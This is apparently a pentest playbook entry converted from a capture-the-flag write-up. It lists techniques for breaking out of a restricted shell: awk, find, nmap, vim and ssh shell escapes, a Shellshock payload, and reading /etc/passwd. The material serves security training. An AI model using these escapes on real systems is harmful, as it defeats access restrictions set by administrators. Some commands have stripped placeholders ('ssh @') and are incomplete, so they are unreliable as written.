---
id: challenge-restricted-shell-bypass-368e7a
name: restricted shell bypass
description: After logged in a shell, sometimes we faced the error such as below when executing commands. The target system uses a restricted shell so we may not be able to execute commonly used commands e.g. ls, cd, etc. We need to bypass the restriction First.
category: pwn
triggers: [restricted shell bypass, general, unknown, restricted, shell, bypass]
tools: [nmap, python, git]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-348706cc4ea4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# restricted shell bypass

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-348706cc4ea4.json` (`TECH-74212EE438975A37`)
**Source validation:** `imported`

## When to use

- restricted shell bypass
- general
- Unknown

## Steps

### 1. Command Enumeration

First check what commands can we execute. Try running varied commands.

```bash
awk 'BEGIN {system("/bin/sh")}'
bash
cat
cd
cp
declare
echo
echo $PATH
echo $SHELL
echo /usr/bin/*
echo /home//bin/*
echo "bash -i" | tee rbypass.sh
env
export
find
find / -name foobar -exec /bin/sh \;
ftp
git
less
ls
nano
nmap
printenv
printf
# List all files in current directory
printf '%s\n' *(D)
pwd
set
sudo
sudo -l
tar
touch
vi
vim
whereis
which
whoami
zip

# Programming languages
perl
php
python
python2
python3
python3.x
ruby

# Commands with absolute path
/bin/bash
/bin/sh
/usr/bin/cat
/usr/bin/ls

# Special characters
>
>>
<
|
&
$
$(whoami)
;
:
'
"
`
```

### 2. Update Environment Variables

If we can execute export command and the desired environment variable (PATH, SHELL, etc.) is not readonly, we can update variables.

```bash
export SHELL=/bin/bash
export PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin
```

### 3. Autocomplete to List Directories

We can see files and directories in the current directory by inputting the following path and entering “Tab” key.

```bash
./.
```

### 4. Copy Shell Command

If we can execute cp command, we can copy /bin/bash or /bin/sh to the current directory.

```bash
cp /bin/bash .
cp /bin/sh .
```

### 5. List/Read Files

If we can use echo or printf command, we can list all files or read files. 1. List 2. Read

```bash
# List all files
echo /*
echo /.* # list hidden files
echo /home//*
echo /home//.* # list hidden files

# List all files in current directory
printf '%s\n' *(D)
```

### 6. List/Read Files (command 2)

If we can use echo or printf command, we can list all files or read files. 1. List 2. Read

```bash
while read line; do echo $line; done < /etc/passwd; echo $line
```

### 7. Nmap

If we can use nmap command, we can escape the restricted shell with the interactive mode.

```bash
nmap --interactive
nmap> !sh
```

### 8. Vi/Vim Editor

If we can use vi or vim command, we can update the SHELL variable in the vi/vim editor.

```bash
vim # or vi

# In vi/vim editor
:set shell=/bin/bash
:shell
```

### 9. SSH Flags

If we can enter the shell, run tab-completion by pushing “Tab” key. We may be able to retrieve commands available.

```bash
# -t: Force pseudo-terminal allocation
ssh @ -t "/bin/bash"
ssh @ -t "/bin/sh"
ssh @ -t "bash --noprofile"
# Shellshock
ssh @ "() {:;}; /bin/bash"
```

## Placeholders to review

`BEGIN`, `SHELL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
